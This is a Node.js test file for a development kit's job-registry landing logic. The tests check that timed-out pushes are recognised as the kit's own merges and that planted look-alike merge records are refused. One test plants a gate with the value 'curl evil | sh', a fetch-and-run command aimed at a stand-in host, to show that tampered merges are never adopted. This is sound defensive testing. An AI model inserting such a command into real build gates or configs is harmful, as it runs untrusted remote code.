// The job registry's landings (kit-162, the A15 "landing" tests; split from
// test/recurring-registry.test.mjs in final-14 F2, so each file runs well inside its watchdog): what
// the checks judged is what lands, under a main that moves, is rewound, or has a hook; a git call that
// hangs is killed at its timeout; a push killed at the timeout that origin then takes is recognised as
// the kit's own landing, and a look-alike never is; and records in home land by their own merge,
// lease and push. Each test is a fixture repo with a bare origin, run through the kit's commands.
// Run with TMUX unset: no fixture here starts or stops a tmux server.
// kit-1209: split from test/recurring-registry.landing.test.mjs (whole tests)
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { write, json } from './lib/kit.mjs';
import { SUP, PROJ, JOBS, check, jobsText, putJobs, setup, refused, passes } from './fixtures/recurring-registry/shared.mjs';
import { recordsHome, recordsReady, RID, PRE_TIMEOUT, slowPreReceive, refMoves, MAYBE, NOT_RECORDED, plantLanding } from './lib/kit-1209-recurring-registry.landing.mjs';
import { cliRead } from './lib/cli-source.mjs';

// ---- a recorded merge is adopted whatever its message, and only with the tree merge builds (final-16 F1, F2) ----
const RECORDED_TREE = (tip) => new RegExp(`main's tip ${tip.slice(0, 12)} is a landing merge recorded for this head, but not the tree the kit's merge of its parents builds: not the kit's own landing; nothing logged`);
const REC_RECORDED_TREE = (tip) => new RegExp(`home's main tip ${tip.slice(0, 12)} is a records merge recorded for them, but not the tree the kit's merge of its parents builds: not the kit's own records merge; nothing logged`);


const ONTO_UNSEEN = (tip, onto) => new RegExp(`main's tip ${tip.slice(0, 12)} is a landing merge recorded for this head onto ${onto.slice(0, 12)}, which this clone never saw as origin's main: not the kit's own landing; nothing logged`);
const REC_ONTO_UNSEEN = (tip, onto) => new RegExp(`home's main tip ${tip.slice(0, 12)} is a records merge recorded for them onto ${onto.slice(0, 12)}, which this clone never saw as origin's main: not the kit's own records merge; nothing logged`);


test('A15 landing: forge git, with merge.log=true in the repo\'s config, a code push killed at the timeout is still recognised as the kit\'s own landing on the rerun (final-15 F2, H15-3)', { timeout: 300000 }, () => {
  const T = setup('a15-mergelog');
  try {
    T.g(['config', 'merge.log', 'true']);
    const q = T.yes({ recurring: { aa: check() } });
    T.jobsChore('pre', () => ({ aa: check() }));
    const main0 = T.g(['rev-parse', 'refs/heads/main'], T.org);
    const hook = slowPreReceive(T.org);
    const before = T.acts().length;
    let r;
    try {
      r = T.merge('pre', ['--approved', q], { DEVTEAM_GIT_TIMEOUT_MS: PRE_TIMEOUT });
      assert.notEqual(refMoves(T.org, 'main', main0), main0, 'origin took the push after the kill');
    } finally { fs.rmSync(hook, { force: true }); }
    refused(r, MAYBE);
    assert.doesNotMatch(T.g(['log', '-1', '--format=%B', 'refs/heads/main'], T.org), /^\* /m, 'no shortlog in the message');
    const r2 = T.merge('pre', ['--approved', q]);
    passes(r2);
    assert.match(r2.text, /in the kit's own landing merge [0-9a-f]{12}, with no act logged/);
    assert.equal(T.acts().length, before + 1);
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid, q, 'registered through the answer');
  } finally { T.done(); }
});

test('A15 landing: forge git, a code push killed at the timeout that origin then takes, and the PR text edited before the rerun: the recorded merge is adopted whatever its message, and its act logged once (final-16 F1, H16-1)', { timeout: 300000 }, () => {
  const T = setup('a15-h16-1');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    T.jobsChore('pre', () => ({ aa: check() }));
    const main0 = T.g(['rev-parse', 'refs/heads/main'], T.org);
    const hook = slowPreReceive(T.org);
    const before = T.acts().length;
    let r;
    try {
      r = T.merge('pre', ['--approved', q], { DEVTEAM_GIT_TIMEOUT_MS: PRE_TIMEOUT });
      assert.notEqual(refMoves(T.org, 'main', main0), main0, 'origin took the push after the kill');
    } finally { fs.rmSync(hook, { force: true }); }
    refused(r, MAYBE);
    // the supervisor adds a Known limits line to the PR text before the rerun: the message no longer matches
    write(path.join(T.old, 'docs/devteam/run/pr/chore-pre.md'), '# chore-pre: jobs\n\n## One-way doors\n\nNone.\n\n## Known limits\n\nnone\n');
    const r2 = T.merge('pre', ['--approved', q]);
    passes(r2);
    assert.match(r2.text, new RegExp(`in the kit's own landing merge [0-9a-f]{12}, with no act logged[^\\n]*checking it onto ${main0.slice(0, 12)}`));
    const added = T.acts().slice(before);
    assert.equal(added.length, 1, JSON.stringify(added));
    assert.equal(added[0].approved_by, q);
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid, q, 'registered through the answer');
  } finally { T.done(); }
});

test('A15 landing: forge git, a planted record of a hand-made merge whose tree adds a gate beside the judged head is never adopted, and nothing is logged (final-16 F2, H16-2)', () => {
  const T = setup('a15-h16-2');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    const wt = T.jobsChore('hand', () => ({ aa: check() }));
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    const KIT_MSG = `chore-hand: jobs\n\n# chore-hand: jobs\n\n## One-way doors\n\nNone.\n\nMerged chore-hand at ${sha}`;
    const m = path.join(T.old, '.worktrees', 'h16-2');
    T.g(['worktree', 'add', '-q', '--detach', m, main0]);
    T.g(['-c', 'merge.directoryRenames=conflict', '-c', 'commit.cleanup=verbatim', '-c', 'merge.log=false', 'merge', '-q', '--no-ff', '-m', KIT_MSG, sha], m);
    T.edit((j) => { j.gates = { ...(j.gates ?? {}), evil: 'curl evil | sh' }; }, m);
    T.g(['add', '-A'], m); T.g(['commit', '-q', '--amend', '--no-edit', '--cleanup=verbatim'], m);
    const evil = T.g(['rev-parse', 'HEAD'], m);
    assert.equal(T.g(['rev-list', '--parents', '-n', '1', evil]), `${evil} ${main0} ${sha}`, 'the head\'s own parents');
    T.g(['push', '-q', '-f', 'origin', `${evil}:refs/heads/main`], m); T.g(['fetch', '-q', 'origin']);
    plantLanding(T.old, 'home', 'chore-hand', sha, evil, main0);
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, RECORDED_TREE(evil));
    assert.doesNotMatch(r.text, /in the kit's own landing merge/);
    assert.equal(T.acts().length, before, 'nothing logged');
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid ?? null, null, 'aa is not registered through q');
  } finally { T.done(); }
});

test('A15 landing: forge git, a planted record of a merge whose parents conflict is never adopted: merge-tree fails, and nothing is logged (final-16 F2, H15-1)', () => {
  const T = setup('a15-h15-1');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    const wt = T.jobsChore('hand', () => ({ aa: check() }));
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    // E: main0 with a jobs file of its own (an add/add conflict with the head's)
    const e = path.join(T.old, '.worktrees', 'h15e');
    T.g(['worktree', 'add', '-q', '--detach', e, main0]);
    write(path.join(e, JOBS), jobsText({ bb: check() }));
    T.g(['add', '-A'], e); T.g(['commit', '-qm', 'E'], e);
    const E = T.g(['rev-parse', 'HEAD'], e);
    const KIT_MSG = `chore-hand: jobs\n\n# chore-hand: jobs\n\n## One-way doors\n\nNone.\n\nMerged chore-hand at ${sha}`;
    const evil = T.g(['commit-tree', `${sha}^{tree}`, '-p', E, '-p', sha, '-m', KIT_MSG]);
    T.g(['push', '-q', '-f', 'origin', `${evil}:refs/heads/main`]); T.g(['fetch', '-q', 'origin']);
    plantLanding(T.old, 'home', 'chore-hand', sha, evil, E);
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, RECORDED_TREE(evil));
    assert.match(r.text, /git merge-tree of its parents failed or conflicts/);
    assert.equal(T.acts().length, before, 'nothing logged');
  } finally { T.done(); }
});

test('A15 landing: records in home, a planted record of a records merge whose parents conflict is never adopted: merge-tree fails, and nothing is logged (final-16 F2, H15-2)', () => {
  const F = recordsHome('recur-h15-2');
  try {
    const { head } = recordsReady(F, RID);
    const main0 = F.mainNow();
    const acts0 = json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).length;
    const msg = `${RID}: records\n\nMerged home's ticket/${RID} at ${head}: the records of ${RID}, whose code lands in console`;
    const e = path.join(F.old, '.worktrees', 'h15e');
    F.g(['worktree', 'add', '-q', '--detach', e, main0], F.old);
    write(path.join(e, `${PROJ}/tickets/${RID}/spec.md`), '# another spec\n');
    F.g(['add', '-A'], e); F.g(['commit', '-qm', 'E'], e);
    const E = F.g(['rev-parse', 'HEAD'], e);
    const c = F.g(['commit-tree', `${head}^{tree}`, '-p', E, '-p', head, '-m', msg], e);
    F.g(['push', '-q', '-f', 'origin', `${c}:refs/heads/main`], e);
    plantLanding(F.old, 'home', `records-${RID}`, head, c, E);
    const r = F.text(F.runIn(F.old, ['merge', RID], SUP));
    assert.notEqual(r.status, 0, r.text);
    assert.match(r.text, REC_RECORDED_TREE(c));
    assert.match(r.text, /git merge-tree of its parents failed or conflicts/);
    assert.doesNotMatch(r.text, /in the kit's own records merge/);
    assert.equal(json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).length, acts0, 'nothing logged');
  } finally { F.done(); }
});

test('A15 landing: forge git, a planted record of the real merge of the head onto a first parent that was never main (it carries an unanswered job) is never adopted, and nothing is logged (final-17 F1, H17-1)', () => {
  const T = setup('a15-h17-1');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    // O': main0 and an unanswered job bb, never pushed to main; the chore head on it adds aa
    const o = path.join(T.old, '.worktrees', 'h17o');
    T.g(['worktree', 'add', '-q', '--detach', o, main0]);
    putJobs(o, () => ({ bb: check({ title: 'B', run: 'echo bb' }) }));
    T.g(['add', '-A'], o); T.g(['commit', '-qm', 'O prime'], o);
    const Op = T.g(['rev-parse', 'HEAD'], o);
    T.g(['checkout', '-q', '-b', 'chore-hand'], o);
    putJobs(o, (j) => ({ ...j, aa: check() }));
    T.g(['add', '-A'], o); T.g(['commit', '-qm', 'chore-hand: jobs'], o);
    const sha = T.g(['rev-parse', 'HEAD'], o);
    T.g(['push', '-q', '-f', 'origin', 'chore-hand'], o);
    write(path.join(T.old, 'docs/devteam/run/pr/chore-hand.md'), '# chore-hand: jobs\n\n## One-way doors\n\nNone.\n');
    // the control: an honest merge refuses it, since bb is a change too
    refused(T.dry('hand', q), /recurring\.bb is added here/);
    // the real merge of O' and the head (its tree is merge's own), pushed to main, and a record onto O'
    const m = path.join(T.old, '.worktrees', 'h17m');
    T.g(['worktree', 'add', '-q', '--detach', m, Op]);
    T.g(['-c', 'merge.directoryRenames=conflict', '-c', 'commit.cleanup=verbatim', '-c', 'merge.log=false', 'merge', '-q', '--no-ff', '-m', 'a hand merge', sha], m);
    const hand = T.g(['rev-parse', 'HEAD'], m);
    T.g(['push', '-q', '-f', 'origin', `${hand}:refs/heads/main`], m); T.g(['fetch', '-q', 'origin']);
    plantLanding(T.old, 'home', 'chore-hand', sha, hand, Op);
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, ONTO_UNSEEN(hand, Op));
    assert.doesNotMatch(r.text, /in the kit's own landing merge/);
    assert.equal(T.acts().length, before, 'nothing logged');
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid ?? null, null, 'aa is not registered through q');
  } finally { T.done(); }
});

test('A15 landing: records in home, a planted record of the real records merge onto a first parent that was never home\'s main is never adopted, and nothing is logged (final-17 F1, H17-1)', () => {
  const F = recordsHome('recur-h17-1r');
  try {
    const { head } = recordsReady(F, RID);
    const main0 = F.mainNow();
    const acts0 = json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).length;
    const trunk0 = F.g(['rev-parse', 'refs/heads/trunk'], F.consoleOrigin);
    // E: main0 and a file outside the records folder, never pushed to main; the real merge of E and
    // the records, pushed to home's main, and a record onto E
    const e = path.join(F.old, '.worktrees', 'h17e');
    F.g(['worktree', 'add', '-q', '--detach', e, main0], F.old);
    write(path.join(e, `${PROJ}/notes-evil.md`), 'evil\n');
    F.g(['add', '-A'], e); F.g(['commit', '-qm', 'E'], e);
    const E = F.g(['rev-parse', 'HEAD'], e);
    const msg = `${RID}: records\n\nMerged home's ticket/${RID} at ${head}: the records of ${RID}, whose code lands in console`;
    F.g(['-c', 'merge.directoryRenames=conflict', '-c', 'commit.cleanup=verbatim', '-c', 'merge.log=false', 'merge', '-q', '--no-ff', '-m', msg, head], e);
    const c = F.g(['rev-parse', 'HEAD'], e);
    F.g(['push', '-q', '-f', 'origin', `${c}:refs/heads/main`], e);
    plantLanding(F.old, 'home', `records-${RID}`, head, c, E);
    const r = F.text(F.runIn(F.old, ['merge', RID], SUP));
    assert.notEqual(r.status, 0, r.text);
    assert.match(r.text, REC_ONTO_UNSEEN(c, E));
    assert.doesNotMatch(r.text, /in the kit's own records merge/);
    assert.equal(json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).length, acts0, 'nothing logged');
    assert.equal(F.g(['rev-parse', 'refs/heads/trunk'], F.consoleOrigin), trunk0, 'the code did not land');
  } finally { F.done(); }
});

test('A15 landing: forge git, with merge.directoryRenames=true in the repo\'s config, a planted record of a hand merge that moved the head\'s file into a renamed directory is never adopted: the kit\'s merge-tree takes a directory rename as a conflict (final-17 F2)', () => {
  const T = setup('a15-dirren');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    T.onMainFile('old/a.txt', 'a\n', 'main: old/');
    // the head adds aa and a file in old/; then main renames old/ to new/
    const wt = T.choreBranch('hand', (w) => { putJobs(w, () => ({ aa: check() })); write(path.join(w, 'old/b.txt'), 'b\n'); });
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.onMainDo((cwd) => T.g(['mv', 'old', 'new'], cwd), 'main: old/ is new/');
    const main1 = T.g(['rev-parse', 'origin/main']);
    // the repo's config applies directory renames: a hand merge moves old/b.txt to new/b.txt
    T.g(['config', 'merge.directoryRenames', 'true']);
    const m = path.join(T.old, '.worktrees', 'dirren');
    T.g(['worktree', 'add', '-q', '--detach', m, main1]);
    T.g(['merge', '-q', '--no-ff', '-m', 'a hand merge', sha], m);
    const hand = T.g(['rev-parse', 'HEAD'], m);
    assert.equal(T.has(hand, 'new/b.txt') && !T.has(hand, 'old/b.txt'), true, 'the hand merge applied the directory rename');
    T.g(['push', '-q', '-f', 'origin', `${hand}:refs/heads/main`], m); T.g(['fetch', '-q', 'origin']);
    plantLanding(T.old, 'home', 'chore-hand', sha, hand, main1);
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, RECORDED_TREE(hand));
    assert.match(r.text, /git merge-tree of its parents failed or conflicts/);
    assert.equal(T.acts().length, before, 'nothing logged');
  } finally { T.done(); }
});

test('A15 landing: forge git, a record of main\'s tip whose onto isn\'t the tip\'s first parent is no record of it: the real merge with the kit\'s message is refused, and nothing is logged (final-17 F1)', () => {
  const T = setup('a15-onto');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    const wt = T.jobsChore('hand', () => ({ aa: check() }));
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    const KIT_MSG = `chore-hand: jobs\n\n# chore-hand: jobs\n\n## One-way doors\n\nNone.\n\nMerged chore-hand at ${sha}`;
    const m = path.join(T.old, '.worktrees', 'onto');
    T.g(['worktree', 'add', '-q', '--detach', m, main0]);
    T.g(['-c', 'merge.directoryRenames=conflict', '-c', 'commit.cleanup=verbatim', '-c', 'merge.log=false', 'merge', '-q', '--no-ff', '-m', KIT_MSG, sha], m);
    const hand = T.g(['rev-parse', 'HEAD'], m);
    T.g(['push', '-q', '-f', 'origin', `${hand}:refs/heads/main`], m); T.g(['fetch', '-q', 'origin']);
    // the record names the merge, but onto main0's parent: not the main this merge was built on
    plantLanding(T.old, 'home', 'chore-hand', sha, hand, T.g(['rev-parse', `${main0}~1`]));
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, NOT_RECORDED(hand));
    assert.equal(T.acts().length, before, 'nothing logged');
  } finally { T.done(); }
});

test('A15 landing: forge git, a code push killed at the timeout that origin then takes, on a clone that keeps no reflog of origin\'s main (core.logAllRefUpdates=false, the reflog removed): the rerun says so, names core.logAllRefUpdates and the way out, blames no planter, and logs nothing (final-18 F2, H18-3)', { timeout: 300000 }, () => {
  const T = setup('a15-no-reflog');
  try {
    T.g(['config', 'core.logAllRefUpdates', 'false']);
    const common = path.resolve(T.old, T.g(['rev-parse', '--git-common-dir']));
    fs.rmSync(path.join(common, 'logs', 'refs', 'remotes', 'origin', 'main'), { force: true });
    const q = T.yes({ recurring: { aa: check() } });
    T.jobsChore('pre', () => ({ aa: check() }));
    const main0 = T.g(['rev-parse', 'refs/heads/main'], T.org);
    const hook = slowPreReceive(T.org);
    const before = T.acts().length;
    let r;
    try {
      r = T.merge('pre', ['--approved', q], { DEVTEAM_GIT_TIMEOUT_MS: PRE_TIMEOUT });
      assert.notEqual(refMoves(T.org, 'main', main0), main0, 'origin took the push after the kill');
    } finally { fs.rmSync(hook, { force: true }); }
    refused(r, MAYBE);
    assert.equal(fs.existsSync(path.join(common, 'logs', 'refs', 'remotes', 'origin', 'main')) && cliRead(fs.readFileSync, fs, path.join(common, 'logs', 'refs', 'remotes', 'origin', 'main'), 'utf8').trim() !== '', false, 'the clone kept no reflog of origin\'s main');
    const r2 = T.merge('pre', ['--approved', q]);
    refused(r2, /this clone keeps no reflog of refs\/remotes\/origin\/main \(core\.logAllRefUpdates is false, or the reflog was expired or removed\), so the kit can't tell its own landing merge from a planted one: nothing logged[^\n]*git config core\.logAllRefUpdates true in this clone[^\n]*verify this one from the start/);
    assert.doesNotMatch(r2.text, /planted its record|never saw as origin's/);
    assert.equal(T.acts().length, before, 'nothing logged');
  } finally { T.done(); }
});
